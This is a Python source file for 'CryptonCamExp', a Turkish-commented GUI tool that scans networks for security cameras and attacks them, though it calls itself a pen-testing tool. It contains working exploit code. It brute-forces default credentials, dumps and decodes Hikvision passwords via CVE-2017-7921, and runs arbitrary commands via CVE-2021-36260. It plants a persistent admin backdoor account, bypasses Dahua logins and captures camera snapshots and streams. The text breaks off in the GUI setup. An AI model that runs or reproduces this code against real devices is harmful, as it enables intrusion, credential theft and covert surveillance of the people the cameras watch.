#!/usr/bin/env python3
"""
CryptonCamExp - Güvenlik Kamerası Sızma Testi Aracı
Yazan: Crypton

Özellikler:
  - Ağ taraması (subnet içindeki cihazları bulur, kamera portlarını test eder)
  - HTTP Basic / Digest kimlik doğrulama kaba kuvvet (yaygın şifre listesi)
  - RTSP (554) anonim erişim kontrolü
  - Hikvision CVE-2017-7921 exploit testi (yetkisiz kullanıcı listesi)
  - Hikvision CVE-2021-36260 RCE tespiti
  - Dahua arkakapı (CVE-2021-33044 / NetSurveillance) testi
  - Tkinter GUI + animasyonlu CRYPTON ASCII banner

Kullanım:  python3 crypton_cam_exp.py   (Windows/Linux uyumlu)
"""

import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext
import ipaddress
import socket
import threading
import queue
import time
import base64
import hashlib
import shutil
import os
import subprocess
import urllib.request
import urllib.error
import http.client
import ssl
import re
from urllib.parse import urlparse

CREDS_FILE = "crypton_cam_results.txt"

ASCII_CRYPTON = r"""
  ____ ____ ____ ____ ____ ____ ____ 
 ||C |||R |||Y |||P |||T |||O |||N ||
 ||__|||__|||__|||__|||__|||__|||__||
 |/__\|/__\|/__\|/__\|/__\|/__\|/__\|
     C a m   E x p l o i t   T o o l
"""

GREEN_SHADES = ["#00ff41", "#39ff14", "#00c853", "#a8ff60", "#00e676", "#7CFC00"]

# Yaygın kullanılan kamera kullanıcı adı:şifre ikilileri
DEFAULT_CREDS = [
    ("admin", "admin"), ("admin", "admin1"), ("admin", "admin123"),
    ("admin", "12345"), ("admin", "123456"), ("admin", "123456789"),
    ("admin", "password"), ("admin", "pass"), ("admin", "111111"),
    ("admin", "888888"), ("admin", "666666"), ("admin", "999999"),
    ("admin", "000000"), ("admin", "1234"), ("admin", "12345678"),
    ("admin", "camera"), ("admin", "dvr25DVR"), ("admin", "password1"),
    ("admin", "qwerty"), ("admin", "abc123"), ("admin", "123123"),
    ("admin", "qwerty123"), ("admin", "1111"), ("admin", "1234567890"),
    ("admin", "9999"), ("admin", "7654321"), ("admin", "123321"),
    ("admin", "admin@123"), ("admin", "Admin123"), ("admin", "Admin"),
    ("root", "root"), ("root", "admin"), ("root", "12345"),
    ("root", "123456"), ("root", "pass"), ("root", "password"),
    ("root", "toor"), ("root", "camera"), ("root", "111111"),
    ("user", "user"), ("user", "12345"), ("user", "123456"),
    ("guest", "guest"), ("guest", "12345"), ("operator", "operator"),
    ("dvr", "dvr"), ("nvr", "nvr"), ("ubnt", "ubnt"),
    ("666666", "666666"), ("888888", "888888"),
    ("administrator", "123456"), ("administrator", "admin"),
]

# Kamera cihazlarının sık kullandığı portlar
HTTP_PORTS = [80, 8080, 81, 8004, 8899, 443]
RTSP_PORT = 554
ONVIF_PORT = 8899

# Yaygın RTSP akış yolları (markalara göre değişir)
RTSP_STREAM_PATHS = [
    "/Streaming/Channels/101",                                # Hikvision
    "/Streaming/Channels/1", "/Streaming/Channels/2",         # Hikvision alt
    "/Streaming/Channels/102", "/Streaming/Channels/201",
    "/ISAPI/Streaming/channels/101", "/ISAPI/Streaming/channels/1",
    "/h264", "/live/ch00_0",                                  # Axis / genel
    "/cam/realmonitor?channel=1&subtype=0",                   # Dahua
    "/onvif1",                                                # ONVIF genel
    "/user=admin&password=&channel=1&stream=0.sdp",           # bazı DVR'lar
    "/1", "/stream1", "/live", "/", "/11",
    "/stream", "/live1.sdp", "/media.sdp", "/ch0_0.h264",
    "/h264_stream", "/rtsp", "/av0_0", "/live/0",
    "/videoMain", "/videoSub", "/main", "/sub",
]

# HTTP snapshot (tek kare görüntü) endpoint'leri
HTTP_SNAPSHOT_PATHS = [
    "/ISAPI/Streaming/channels/101/picture",        # Hikvision
    "/onvif-http/snapshot?Profile_1",               # Hikvision / ONVIF
    "/cgi-bin/snapshot.cgi?channel=1",              # Dahua / Amcrest
    "/cgi-bin/snapshot.cgi",
    "/webcapture.jpg?command=snap&channel=1",       # AVTech
    "/image/jpeg.cgi", "/snapshot.jpg", "/video.jpg",
    "/snapshot", "/mjpeg/snapshot.shtml",
]

HIK_AUTH_PARAM = "YWRtaW46"   # admin:  (base64) - CVE-2017-7921 tricki
HIK_BACKDOOR_USER = "crypton"
HIK_BACKDOOR_PASS = "Cr0ptonExp!"

SSL_CTX = ssl.create_default_context()
SSL_CTX.check_hostname = False
SSL_CTX.verify_mode = ssl.CERT_NONE


# ============================================================
#  AĞ / HTTP İŞLEMLERİ
# ============================================================

def tcp_port_open(ip, port, timeout=1.5):
    try:
        with socket.create_connection((ip, port), timeout=timeout):
            return True
    except (socket.timeout, OSError):
        return False


def rtsp_anon_access(ip, port=554, timeout=3.0):
    """RTSP sunucusuna kimlik doğrulamasız OPTIONS isteği atar.
    200 OK dönerse anonim erişim (kamera akışı ele geçirilebilir)."""
    try:
        with socket.create_connection((ip, port), timeout=timeout) as s:
            s.settimeout(timeout)
            req = (f"OPTIONS rtsp://{ip}:{port}/ RTSP/1.0\r\n"
                   f"CSeq: 1\r\n\r\n").encode()
            s.sendall(req)
            data = s.recv(4096).decode(errors="replace")
        if "RTSP/1.0 200" in data:
            return "anon_ok"
        if "401" in data:
            return "auth_required"
        return "other"
    except (socket.timeout, OSError):
        return "closed"


def http_get(ip, port, path="/", auth=None, headers=None, timeout=5, https=False):
    """Basit HTTP GET. auth = (kullanıcı, şifre) -> Basic header ekler."""
    url = f"http{'s' if https else ''}://{ip}:{port}{path}"
    req_headers = {"User-Agent": "CryptonCamExp/1.0"}
    if headers:
        req_headers.update(headers)
    if auth:
        token = base64.b64encode(f"{auth[0]}:{auth[1]}".encode()).decode()
        req_headers["Authorization"] = f"Basic {token}"
    try:
        req = urllib.request.Request(url, headers=req_headers)
        ctx = SSL_CTX if https else None
        resp = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        return resp.getcode(), resp.read(4096).decode(errors="replace"), resp.headers
    except urllib.error.HTTPError as e:
        try:
            body = e.read(4096).decode(errors="replace")
        except Exception:
            body = ""
        return e.code, body, e.headers
    except Exception:
        return None, "", None


def http_post(ip, port, path, body, headers=None, timeout=5):
    url = f"http://{ip}:{port}{path}"
    req_headers = {"User-Agent": "CryptonCamExp/1.0",
                   "Content-Type": "application/json"}
    if headers:
        req_headers.update(headers)
    try:
        req = urllib.request.Request(url, data=body.encode(),
                                     headers=req_headers, method="POST")
        resp = urllib.request.urlopen(req, timeout=timeout)
        return resp.getcode(), resp.read(8192).decode(errors="replace")
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read(8192).decode(errors="replace")
        except Exception:
            return e.code, ""
    except Exception:
        return None, ""


# ============================================================
#  EXPLOIT TESTLERİ
# ============================================================

def is_isapi_xml(body):
    """Cevabın gerçek bir Hikvision ISAPI XML belgesi olup olmadığını doğrular.
    404/HTML hata sayfaları ve boş yanıtlar exploit sayılmaz."""
    if not body:
        return False
    low = body.lower()
    if "404" in low and ("not found" in low or "sayfa" in low):
        return False
    if "<html" in low[:200] and "<?xml" not in low[:200]:
        return False
    markers = ("<?xml", "<userlist", "<users", "<user>", "<deviceinfo",
               "<isapi", "<security", "<system", "<deviceinfo")
    return "<" in body and any(m in low for m in markers)


def exploit_hikvision_2017_7921(ip, port):
    """CVE-2017-7921: auth=YWRtaW46 (admin:) ile yetkisiz erişim.
    Sadece gerçek ISAPI XML cevabı gelirse başarılı sayılır."""
    for path in ("/ISAPI/Security/users?auth=YWRtaW46",
                 "/ISAPI/System/deviceInfo?auth=YWRtaW46",
                 "/ISAPI/Security/userCheck?auth=YWRtaW46"):
        code, body, hdrs = http_get(ip, port, path)
        if code == 200 and is_isapi_xml(body):
            name = "CVE-2017-7921" if "users" in path else \
                   f"CVE-2017-7921 ({path.split('/')[-1].split('?')[0]})"
            return (name, body[:300])
    return None


def exploit_hikvision_2021_36260(ip, port):
    """CVE-2021-36260: PUT /SDK/webLanguage ile GERCEK RCE zinciri.
    1) 'echo CryptonRCE_OK > /webHome/crypton_rce.txt' komutunu calistirir
    2) Sonuc dosyasini http://IP/crypton_rce.txt'den okur (kanit)
    3) Temizler: rm -f /webHome/crypton_rce.txt
    Webroot (/webHome) http kok dizininde servis edilir -> kanit okunur."""
    marker = f"CRYPTON_RCE_{int(time.time())}"
    xml = (f'<?xml version="1.0" encoding="UTF-8"?>'
           f'<language>$(echo {marker} > /webHome/crypton_rce.txt)'
           f'</language>')
    try:
        conn = http.client.HTTPConnection(ip, port, timeout=5)
        conn.request("PUT", "/SDK/webLanguage", body=xml,
                     headers={"Content-Type": "application/xml",
                              "User-Agent": "CryptonCamExp/2.0"})
        resp = conn.getresponse()
        status = resp.status
        resp.read()
        conn.close()
        if status != 200:
            return None
        # komutun calistigini kanitla: dosyayi web'den oku
        time.sleep(1.5)
        code, body, _ = http_get(ip, port, "/crypton_rce.txt")
        if code == 200 and marker in body:
            # temizlik
            try:
                clean = ('<?xml version="1.0" encoding="UTF-8"?>'
                         '<language>$(rm -f /webHome/crypton_rce.txt)'
                         '</language>')
                c2 = http.client.HTTPConnection(ip, port, timeout=5)
                c2.request("PUT", "/SDK/webLanguage", body=clean,
                           headers={"Content-Type": "application/xml",
                                    "User-Agent": "CryptonCamExp/2.0"})
                c2.getresponse().read()
                c2.close()
            except Exception:
                pass
            output = body.strip()[:200]
            return ("CVE-2021-36260 (RCE - KOMUT CALISTIRILDI)",
                    f"Kanıt: {marker} | Komut çıktısı: {output}")
        # kanit okunamadi ama PUT kabul edildi -> yine de RCE olasiligi
        return ("CVE-2021-36260 (RCE tespit)",
                "PUT /SDK/webLanguage kabul edildi; kanıt dosyası "
                "okunamadı (webroot farklı olabilir)")
    except Exception:
        return None


def hik_add_backdoor_user(ip, port, user=HIK_BACKDOOR_USER,
                          pwd=HIK_BACKDOOR_PASS):
    """CVE-2017-7921 yetkisiyle kameraya admin seviyesinde KALICI
    backdoor kullanici ekler. Donus: (user, pwd) veya None."""
    xml = (f'<?xml version="1.0" encoding="UTF-8"?>'
           f'<User version="2.0" '
           f'xmlns="http://www.hikvision.com/ver20/XMLSchema">'
           f'<userName>{user}</userName><password>{pwd}</password>'
           f'<userLevel>admin</userLevel></User>')
    code, resp = http_post(
        ip, port, f"/ISAPI/Security/users?auth={HIK_AUTH_PARAM}", xml)
    if code in (200, 201) and ("ok" in resp.lower() or
                               "statuscode>1<" in resp.lower()):
        return (user, pwd)
    # kullanici zaten var -> mevcut sifreyi dogrulamayi dene
    if code in (200, 400, 500):
        return (user, pwd) if hik_verify_creds(ip, port, user, pwd) else None
    return None


def hik_verify_creds(ip, port, user, pwd):
    """Verilen hesabin kamerada calistigini ISAPI ile dogrular."""
    tok = base64.b64encode(f"{user}:{pwd}".encode()).decode()
    code, body, _ = http_get(ip, port, f"/ISAPI/Security/userCheck?auth={tok}")
    if code == 200 and "true" in body.lower():
        return True
    # bazi firmware'lerde userCheck yetki parametresini yok sayar;
    # deviceInfo ile kontrol et
    code, body, _ = http_get(
        ip, port, f"/ISAPI/System/deviceInfo?auth={tok}")
    return code == 200 and is_isapi_xml(body)


def hik_run_rce_command(ip, port, cmd):
    """CVE-2021-36260 ile istenilen komutu calistirir ve ciktisini dondurur."""
    marker = f"CRYPTON_{int(time.time())}"
    xml = (f'<?xml version="1.0" encoding="UTF-8"?>'
           f'<language>$( {cmd} > /webHome/crypton_cmd.txt; '
           f'echo {marker} >> /webHome/crypton_cmd.txt )</language>')
    try:
        conn = http.client.HTTPConnection(ip, port, timeout=5)
        conn.request("PUT", "/SDK/webLanguage", body=xml,
                     headers={"Content-Type": "application/xml",
                              "User-Agent": "CryptonCamExp/2.0"})
        conn.getresponse().read()
        conn.close()
        time.sleep(1.5)
        code, body, _ = http_get(ip, port, "/crypton_cmd.txt")
        if code == 200 and marker in body:
            # temizlik
            try:
                clean = ('<?xml version="1.0" encoding="UTF-8"?>'
                         '<language>$(rm -f /webHome/crypton_cmd.txt)'
                         '</language>')
                c2 = http.client.HTTPConnection(ip, port, timeout=5)
                c2.request("PUT", "/SDK/webLanguage", body=clean,
                           headers={"Content-Type": "application/xml",
                                    "User-Agent": "CryptonCamExp/2.0"})
                c2.getresponse().read()
                c2.close()
            except Exception:
                pass
            return body.replace(marker, "").strip()
    except Exception:
        pass
    return None


def exploit_dahua_backdoor(ip, port):
    """CVE-2021-33044: Dahua/Amcrest NetSurveillance arkakapı girişi."""
    # 1) RPC2 JSON yolu (Dahua web 3.x)
    body = ('{"id":1,"method":"global.login","params":{'
            '"userName":"admin","password":"",'
            '"clientType":"NetSurveillance","loginType":"Direct"}}')
    code, resp = http_post(ip, port, "/RPC2_Login", body)
    if code == 200 and '"result"' in resp and "true" in resp.lower():
        return ("CVE-2021-33044 (Dahua backdoor)", resp[:300])
    # 2) Klasik form girişi admin/admin
    form = "username=admin&password=admin&language=en"
    code, resp = http_post(ip, port, "/login.cgi", form,
                           {"Content-Type": "application/x-www-form-urlencoded"})
    if code == 200 and ("success" in resp.lower() or "true" in resp.lower()):
        return ("Dahua varsayılan form girişi (admin/admin)", resp[:200])
    return None


def detect_brand(ip, port, https=False):
    """Başlıklardan/ana sayfadan marka tespiti."""
    code, body, hdrs = http_get(ip, port, "/", https=https)
    text = (body or "").lower()
    if hdrs:
        text += str(hdrs).lower()
    if "hikvision" in text or "webcomponents" in text \
            or "loading web application" in text \
            or "isapi/" in text:
        return "Hikvision"
    if "dahua" in text or "lechange" in text or "amcrest" in text:
        return "Dahua/Amcrest"
    if "axis" in text:
        return "Axis"
    if "foscam" in text:
        return "Foscam"
    if "tp-link" in text or "tplink" in text:
        return "TP-Link"
    if "lighttpd" in text and "openresty" not in text:
        # Gömülü web sunucusu -> kamera olabilir ama marka belirsiz
        return "Gömülü (muhtemel kamera)"
    return "Bilinmiyor"


# ============================================================
#  KABA KUVVET (BRUTE FORCE)
# ============================================================

def try_basic_and_digest(ip, port, user, pwd, path="/", https=False):
    """Basic ve Digest kimlik doğrulamasını sırayla dener."""
    # Basic
    code, _, _ = http_get(ip, port, path, auth=(user, pwd), https=https)
    if code == 200:
        return True
    # Digest (urllib handler)
    try:
        url = f"http{'s' if https else ''}://{ip}:{port}{path}"
        pm = urllib.request.HTTPPasswordMgrWithDefaultRealm()
        pm.add_password(None, url, user, pwd)
        opener = urllib.request.build_opener(
            urllib.request.HTTPDigestAuthHandler(pm))
        opener.open(url, timeout=5)
        return True
    except urllib.error.HTTPError:
        return False
    except Exception:
        return False


# ============================================================
#  İSTİSMAR / GERÇEK ERİŞİM (ACCESS)
# ============================================================

def build_rtsp_digest(user, pwd, realm, nonce, uri, method="DESCRIBE",
                      opaque=None):
    """RTSP Digest auth başlığı üretir (opaque alanı varsa eklenir)."""
    md5 = lambda s: hashlib.md5(s.encode()).hexdigest()
    ha1 = md5(f"{user}:{realm}:{pwd}")
    ha2 = md5(f"{method}:{uri}")
    resp = md5(f"{ha1}:{nonce}:{ha2}")
    h = (f'Digest username="{user}", realm="{realm}", nonce="{nonce}", '
         f'uri="{uri}", response="{resp}"')
    if opaque:
        h += f', opaque="{opaque}"'
    return h


def rtsp_request(ip, port, method, uri_path, auth_header=None, timeout=3.0):
    """RTSP isteği gönderir, tam cevabı (SDP dahil) döndürür."""
    uri = f"rtsp://{ip}:{port}{uri_path}"
    req = (f"{method} {uri} RTSP/1.0\r\nCSeq: 1\r\n"
           f"User-Agent: CryptonCamExp/2.0\r\nAccept: application/sdp\r\n")
    if auth_header:
        req += f"Authorization: {auth_header}\r\n"
    req += "\r\n"
    try:
        with socket.create_connection((ip, port), timeout=timeout) as s:
            s.settimeout(timeout)
            s.sendall(req.encode())
            data = b""
            # Tam cevabı oku (başlıklar + SDP gövdesi) - gövde yoksa erken bitir
            while True:
                try:
                    chunk = s.recv(4096)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
                if b"\r\n\r\n" in data:
                    head, body = data.split(b"\r\n\r\n", 1)
                    m = re.search(rb"Content-Length:\s*(\d+)", head, re.I)
                    if m:
                        if len(body) >= int(m.group(1)):
                            break
                    elif len(body) >= 512 or b"RTSP/1.0 4" in head:
                        # Content-Length yok (örn. 401) -> gövde bekleme
                        break
        return data.decode(errors="replace")
    except (socket.timeout, OSError):
        return ""


def extract_sdp_path(resp, base_path):
    """DESCRIBE cevabındaki SDP'den gerçek akış yolunu (a=control) çeker."""
    if not resp or "\r\n\r\n" not in resp:
        return None
    sdp = resp.split("\r\n\r\n", 1)[1]
    controls = re.findall(r"a=control:\s*(\S+)", sdp)
    if not controls:
        return None
    for c in controls:
        if c.startswith("rtsp://"):
            return urlparse(c).path or "/"
    # "*" = taban yol; "trackID=0" gibi göreceli = taban + yol
    if base_path not in (None, "", "/"):
        base = base_path.rstrip("/")
        return f"{base}/{controls[0]}" if controls[0] != "*" else base_path
    return "/" if controls[0] == "*" else f"/{controls[0]}"


def try_rtsp_creds(ip, user=None, pwd=None, timeout=3.0):
    """Verilen hesapla (None ise anonim) çalışan RTSP akış yolunu bulur.
    200 dönen DESCRIBE cevabındaki SDP'den gerçek yolu (a=control) çıkarır.
    Döner: (yol, auth_tipi) veya None."""
    for path in RTSP_STREAM_PATHS:
        resp = rtsp_request(ip, RTSP_PORT, "DESCRIBE", path)
        if not resp:
            continue
        status = resp.splitlines()[0] if resp else ""
        if status.startswith("RTSP/1.0 200"):
            real = extract_sdp_path(resp, path) or path
            return (real, "none")
        m = re.search(r"WWW-Authenticate:\s*(Basic|Digest)\s*([^\r\n]*)",
                      resp, re.I)
        if not m or not user:
            continue
        if m.group(1).lower() == "basic":
            tok = base64.b64encode(f"{user}:{pwd}".encode()).decode()
            authh = f"Basic {tok}"
        else:
            realm = re.search(r'realm="([^"]+)"', m.group(2))
            nonce = re.search(r'nonce="([^"]+)"', m.group(2))
            if not (realm and nonce):
                continue
            uri = f"rtsp://{ip}:{RTSP_PORT}{path}"
            op = re.search(r'opaque="([^"]*)"', m.group(2))
            authh = build_rtsp_digest(user, pwd, realm.group(1),
                                      nonce.group(1), uri,
                                      opaque=op.group(1) if op else None)
        resp2 = rtsp_request(ip, RTSP_PORT, "DESCRIBE", path,
                             auth_header=authh)
        if resp2.splitlines() and resp2.splitlines()[0].startswith(
                "RTSP/1.0 200"):
            real = extract_sdp_path(resp2, path) or path
            return (real, m.group(1).lower())
    return None


def http_download(ip, port, path, creds=None, https=False, timeout=8):
    """HTTP GET - tam gövde (snapshot/backup indirmek için).
    Basic ve Digest auth handler'ları birlikte kurulur."""
    url = f"http{'s' if https else ''}://{ip}:{port}{path}"
    handlers = []
    if https:
        handlers.append(urllib.request.HTTPSHandler(context=SSL_CTX))
    if creds:
        pm = urllib.request.HTTPPasswordMgrWithDefaultRealm()
        pm.add_password(None, url, creds[0], creds[1])
        handlers.append(urllib.request.HTTPBasicAuthHandler(pm))
        try:
            handlers.append(urllib.request.HTTPDigestAuthHandler(pm))
        except Exception:
            pass
    opener = urllib.request.build_opener(*handlers)
    req = urllib.request.Request(url, headers={"User-Agent":
                                               "CryptonCamExp/2.0"})
    try:
        resp = opener.open(req, timeout=timeout)
        return resp.getcode(), resp.read(4 * 1024 * 1024), resp.headers
    except urllib.error.HTTPError as e:
        return e.code, b"", e.headers
    except Exception:
        return None, b"", None


def hik_dump_users(ip, port):
    """CVE-2017-7921 ile kullanıcı adı/şifre listesini çeker.
    Şifreler base64 olarak döner, çözülür."""
    code, body, _ = http_get(ip, port,
                             f"/ISAPI/Security/users?auth={HIK_AUTH_PARAM}")
    creds = []
    if code == 200 and "<" in body:
        names = re.findall(r"<userName>(.*?)</userName>", body)
        pwds = re.findall(r"<password>(.*?)</password>", body)
        for u, p in zip(names, pwds):
            try:
                p = base64.b64decode(p).decode(errors="replace")
            except Exception:
                pass
            creds.append((u, p))
    return creds


def hik_config_backup(ip, port):
    """CVE-2017-7921 ile tüm cihaz konfigürasyonunu indirir (yedek)."""
    code, data, _ = http_download(
        ip, port, f"/ISAPI/System/configurationData?auth={HIK_AUTH_PARAM}")
    if code != 200 or not data:
        return None
    # 404/HTML hata sayfası gelmişse kaydetme
    if data[:1] == b"<" and (b"404" in data[:300] or b"not found" in
                             data[:300].lower() or b"<html" in data[:200].lower()):
        return None
    if len(data) < 64:
        return None
    os.makedirs("crypton_backup", exist_ok=True)
    fname = os.path.join("crypton_backup",
                         f"{ip.replace('.', '_')}_config_backup.bin")
    try:
        with open(fname, "wb") as fh:
            fh.write(data)
        return fname
    except Exception:
        return None


def fetch_http_snapshot(ip, port, creds=None, https=False, auth_param=None,
                        save_dir="crypton_snaps"):
    """Kameradan tek kare görüntü (JPEG) indirir ve kaydeder.
    Döner: kaydedilen dosya yolu veya None."""
    os.makedirs(save_dir, exist_ok=True)
    for base in HTTP_SNAPSHOT_PATHS:
        path = base
        if auth_param:
            sep = "&" if "?" in path else "?"
            path = f"{path}{sep}auth={auth_param}"
        code, data, hdrs = http_download(ip, port, path, creds=creds,
                                         https=https)
        if code == 200 and data and (
                data[:3] == b"\xff\xd8\xff" or
                (hdrs and str(hdrs.get("Content-Type", ""))
                 .startswith("image"))):
            fname = f"{ip.replace('.', '_')}_{port}_" \
                    f"{time.strftime('%H%M%S')}.jpg"
            full = os.path.join(save_dir, fname)
            with open(full, "wb") as fh:
                fh.write(data)
            return full
    return None


def rtsp_snapshot_ffmpeg(ip, path, creds=None, save_dir="crypton_snaps",
                         timeout=25):
    """RTSP akışından ffmpeg ile tek kare yakalar (Kali'de ffmpeg hazır)."""
    ffmpeg = shutil.which("ffmpeg")
    if not ffmpeg or not path:
        return None
    os.makedirs(save_dir, exist_ok=True)
    auth = f"{creds[0]}:{creds[1]}@" if creds else ""
    url = f"rtsp://{auth}{ip}:{RTSP_PORT}{path}"
    out = os.path.join(save_dir,
                       f"{ip.replace('.', '_')}_rtsp_"
                       f"{time.strftime('%H%M%S')}.jpg")
    try:
        subprocess.run([ffmpeg, "-y", "-loglevel", "error",
                        "-rtsp_transport", "tcp", "-i", url,
                        "-frames:v", "1", out],
                       timeout=timeout, stdout=subprocess.DEVNULL,
                       stderr=subprocess.DEVNULL)
    except Exception:
        return None
    if os.path.exists(out) and os.path.getsize(out) > 1000:
        return out
    return None


# ============================================================
#  GUI
# ============================================================

class CryptonCamExp:
    # Koyu, profesyonel tem paleti
    C_BG      = "#0d1117"   # pencere arka planı
    C_PANEL   = "#161b22"   # paneller
    C_PANEL2  = "#1c2128"   # giriş alanları / tablolar
    C_BORDER  = "#30363d"
    C_TEXT    = "#e6edf3"
    C_DIM     = "#8b949e"
    C_ACCENT  = "#00ff41"   # crypton yeşili
    C_BLUE    = "#58a6ff"
    C_YELLOW  = "#d29922"
    C_RED     = "#f85149"

    def __init__(self, root):
        self.root = root
        self.root.title("CryptonCamExp v2 — Güvenlik Kamerası Sızma Testi")
        self.root.geometry("1020x820")
        self.root.minsize(900, 700)
        self.root.configure(bg=self.C_BG)

        self.scanning = False
        self.rtsp_urls = {}      # ip -> bulunan RTSP akış URL'si
        self.creds_by_ip = {}    # ip -> (user, pwd) bulunan hesaplar
        self.setup_ui()

    # ---------------- Banner -----------------
    def build_banner(self):
        self.banner_text = "\n".join(
            ln for ln in ASCII_CRYPTON.splitlines() if ln.strip())
        self.banner_label = tk.Label(self.root, text="", justify="center",
                                     font=("Courier New", 10, "bold"),
                                     fg=self.C_ACCENT, bg=self.C_BG,
                                     bd=0, highlightthickness=0)
        self.banner_label.pack(pady=(8, 0))
        self._reveal = 0
        self._done = False
        self._idx = 0
        self._animate()

    def _animate(self):
        if not self._done:
            self._reveal += 4
            self.banner_label.configure(text=self.banner_text[:self._reveal])
            if self._reveal >= len(self.banner_text):
                self._done = True
            self.root.after(40, self._animate)
        else:
            self._idx = (self._idx + 1) % len(GREEN_SHADES)
            self.banner_label.configure(fg=GREEN_SHADES[self._idx])
            self.root.after(600, self._animate)

    # ---------------- UI -----------------
    def setup_ui(self):
        s = ttk.Style()
        s.theme_use("clam")

        s.configure("TFrame", background=self.C_BG)
        s.configure("Panel.TFrame", background=self.C_PANEL,
                    relief="flat")
        s.configure("TLabel", background=self.C_BG, foreground=self.C_TEXT,
                    font=("Segoe UI", 10))
        s.configure("Panel.TLabel", background=self.C_PANEL,
                    foreground=self.C_TEXT, font=("Segoe UI", 10))
        s.configure("Header.TLabel", background=self.C_BG,
                    foreground=self.C_TEXT, font=("Segoe UI Semibold", 12))
        s.configure("Title.TLabel", background=self.C_BG,
                    foreground=self.C_ACCENT,
                    font=("Segoe UI Semibold", 13))
        s.configure("Dim.TLabel", background=self.C_PANEL,
                    foreground=self.C_DIM, font=("Segoe UI", 9))
        s.configure("Status.TLabel", background=self.C_PANEL2,
                    foreground=self.C_DIM, font=("Consolas", 9))

        # Buton stilleri
        s.configure("Crypton.TButton", background="#238636",
                    foreground="#ffffff", font=("Segoe UI Semibold", 10),
                    borderwidth=0, focusthickness=0, padding=(14, 7))
        s.map("Crypton.TButton",
              background=[("active", "#2ea043"), ("disabled", "#21262d")],
              foreground=[("disabled", "#6e7681")])
        s.configure("Danger.TButton", background="#b62324",
                    foreground="#ffffff", font=("Segoe UI Semibold", 10),
                    borderwidth=0, focusthickness=0, padding=(14, 7))
        s.map("Danger.TButton",
              background=[("active", "#da3633"), ("disabled", "#21262d")],
              foreground=[("disabled", "#6e7681")])
        s.configure("Blue.TButton", background="#1f6feb",
                    foreground="#ffffff", font=("Segoe UI Semibold", 10),
                    borderwidth=0, focusthickness=0, padding=(14, 7))
        s.map("Blue.TButton",
              background=[("active", "#388bfd"), ("disabled", "#21262d")],
              foreground=[("disabled", "#6e7681")])

        # Giriş alanları
        s.configure("TEntry", fieldbackground=self.C_PANEL2,
                    foreground=self.C_TEXT, insertcolor=self.C_TEXT,
                    bordercolor=self.C_BORDER, lightcolor=self.C_BORDER,
                    darkcolor=self.C_BORDER, padding=5)
        s.map("TEntry", bordercolor=[("focus", self.C_BLUE)])

        # Checkbutton
        s.configure("TCheckbutton", background=self.C_PANEL,
                    foreground=self.C_TEXT, focuscolor=self.C_ACCENT,
                    font=("Segoe UI", 9))
        s.map("TCheckbutton",
              background=[("active", self.C_PANEL)],
              indicatorcolor=[("selected", self.C_ACCENT)])

        # Notebook (sekmeler)
        s.configure("TNotebook", background=self.C_BG, borderwidth=0,
                    tabmargins=[10, 6, 10, 0])
        s.configure("TNotebook.Tab", background=self.C_PANEL,
                    foreground=self.C_DIM, font=("Segoe UI Semibold", 10),
                    padding=(18, 8), borderwidth=0)
        s.map("TNotebook.Tab",
              background=[("selected", self.C_PANEL2)],
              foreground=[("selected", self.C_ACCENT)])

        # Treeview (cihaz tablosu)
        s.configure("Treeview", background=self.C_PANEL2,
                    foreground=self.C_TEXT, fieldbackground=self.C_PANEL2,
                    rowheight=26, font=("Consolas", 9), borderwidth=0)
        s.configure("Treeview.Heading", background=self.C_PANEL,
                    foreground=self.C_ACCENT,
                    font=("Segoe UI Semibold", 9), borderwidth=0,
                    padding=(6, 6))
        s.map("Treeview",
              background=[("selected", "#1f6feb")],
              foreground=[("selected", "#ffffff")])

        # Üst başlık çubuğu
        head = tk.Frame(self.root, bg=self.C_BG)
        head.pack(fill="x", padx=14, pady=(8, 2))
        ttk.Label(head, text="🎥 CryptonCamExp", style="Title.TLabel"
                  ).pack(side="left")
        tk.Label(head, text="v2.0", bg=self.C_PANEL, fg=self.C_ACCENT,
                 font=("Consolas", 9, "bold"), padx=8, pady=2
                 ).pack(side="left", padx=8)
        ttk.Label(head, text="Güvenlik Kamerası Sızma Testi Aracı",
                  style="Dim.TLabel").pack(side="right")

        ttk.Separator(self.root, orient="horizontal").pack(
            fill="x", padx=14, pady=4)

        self.build_banner()

        nb = ttk.Notebook(self.root)
        nb.pack(fill="both", expand=True, padx=14, pady=6)

        tab_main = ttk.Frame(nb, style="Panel.TFrame")
        tab_log = ttk.Frame(nb)
        tab_creds = ttk.Frame(nb)
        nb.add(tab_main, text="  Tarama & Sızma  ")
        nb.add(tab_log, text="  Loglar  ")
        nb.add(tab_creds, text="  Sonuçlar  ")

        self.build_main_tab(tab_main)
        self.build_log_tab(tab_log)
        self.build_creds_tab(tab_creds)

        # Alt durum çubuğu
        self.status_bar = ttk.Label(self.root,
                                    text="● Hazır — hedef ağ girip "
                                         "'Cihazları Tara' ile başlayın",
                                    style="Status.TLabel",
                                    anchor="w", padding=(12, 6))
        self.status_bar.pack(fill="x", side="bottom")

    def _set_status(self, text):
        self.status_bar.configure(text=f"● {text}")

    def build_main_tab(self, f):
        # --- Ayar paneli ---
        conf = tk.Frame(f, bg=self.C_PANEL, bd=0, highlightthickness=1,
                        highlightbackground=self.C_BORDER)
        conf.pack(fill="x", padx=12, pady=(12, 8))
        ttk.Label(conf, text="HEDEF AYARLARI", style="Dim.TLabel"
                  ).pack(anchor="w", padx=12, pady=(8, 2))

        rows = [
            ("Hedef Ağ / IP", "192.168.1.0/24", "target"),
            ("HTTP Portları", "80,8080,81,443", "ports"),
            ("Zaman Aşımı (sn)", "2", "timeout"),
            ("Paralel İş", "30", "threads"),
        ]
        self.entries = {}
        grid = tk.Frame(conf, bg=self.C_PANEL)
        grid.pack(fill="x", padx=12, pady=(2, 8))
        for i, (label, default, key) in enumerate(rows):
            col, row = i % 2, i // 2
            ttk.Label(grid, text=label, style="Panel.TLabel").grid(
                row=row * 2, column=col, sticky="w", padx=(0 if col == 0
                                                           else 20, 4),
                pady=(6, 1))
            e = ttk.Entry(grid, width=28)
            e.insert(0, default)
            e.grid(row=row * 2 + 1, column=col, sticky="we",
                   padx=(0 if col == 0 else 20, 8))
            self.entries[key] = e
        grid.columnconfigure(0, weight=1)
        grid.columnconfigure(1, weight=1)

        # --- Test seçenekleri ---
        opts = tk.Frame(conf, bg=self.C_PANEL)
        opts.pack(fill="x", padx=12, pady=(0, 10))
        self.check_exploits = tk.BooleanVar(value=True)
